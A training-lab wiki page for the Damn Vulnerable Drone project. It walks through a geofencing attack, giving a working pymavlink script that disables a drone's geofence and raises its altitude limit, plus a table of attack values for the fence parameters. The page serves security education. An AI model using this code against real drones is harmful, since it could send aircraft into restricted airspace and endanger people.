# Geofencing Attack

**Category:** Denial of Service

**Tagline:** *Manipulating MAVLink messages to alter the geofencing parameters of a drone, allowing it to enter restricted areas or exceed altitude limits.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Geofencing-Attack)

---

## Description

A geofencing attack involves sending malicious MAVLink messages to change the geofencing settings of a drone. This can be used to disable the geofence, change its boundaries, or alter its behavior upon breach, allowing the drone to enter restricted or dangerous areas.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [ArduPilot GeoFencing](https://ardupilot.org/plane/docs/common-geofencing-landing-page.html)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Save the following code as `geo-fencing.py`:

```python
from pymavlink import mavutil
from scapy.all import *
import sys
import socket

def set_param(mav, param_id, param_value, param_type):
    return mav.param_set_encode(
        target_system=mav.target_system,
        target_component=mav.target_component,
        param_id=param_id.encode('utf-8'),
        param_value=param_value,
        param_type=param_type
    ).pack(mav)

def disable_geofence(master):
    """Disable geofencing by setting FENCE_ENABLE to 0"""
    master.mav.param_set_send(
        master.target_system,
        master.target_component,
        b'FENCE_ENABLE',
        0,  # 0 = disabled
        mavutil.mavlink.MAV_PARAM_TYPE_INT8
    )
    print("Geofence disabled!")

def set_max_altitude(master, new_max_alt):
    """Set maximum altitude to a higher value"""
    master.mav.param_set_send(
        master.target_system,
        master.target_component,
        b'FENCE_ALT_MAX',
        new_max_alt,
        mavutil.mavlink.MAV_PARAM_TYPE_REAL32
    )
    print(f"Max altitude set to {new_max_alt}m")
```

### Step 3. Connect and Attack

```python
master = mavutil.mavlink_connection('tcp:10.13.0.3:5760')
master.wait_heartbeat()

# Disable geofence entirely
disable_geofence(master)

# Or expand altitude limit to 9999m
set_max_altitude(master, 9999)
```

### Step 4. Run the Script

```bash
python3 geo-fencing.py
```

### Key Geofence Parameters

| Parameter | Description | Attack Value |
|-----------|-------------|--------------|
| `FENCE_ENABLE` | Enable/disable geofence | `0` (disable) |
| `FENCE_ALT_MAX` | Maximum altitude (meters) | `9999` |
| `FENCE_RADIUS` | Max radius from home (meters) | `99999` |
| `FENCE_ACTION` | Action on breach | `0` (report only) |
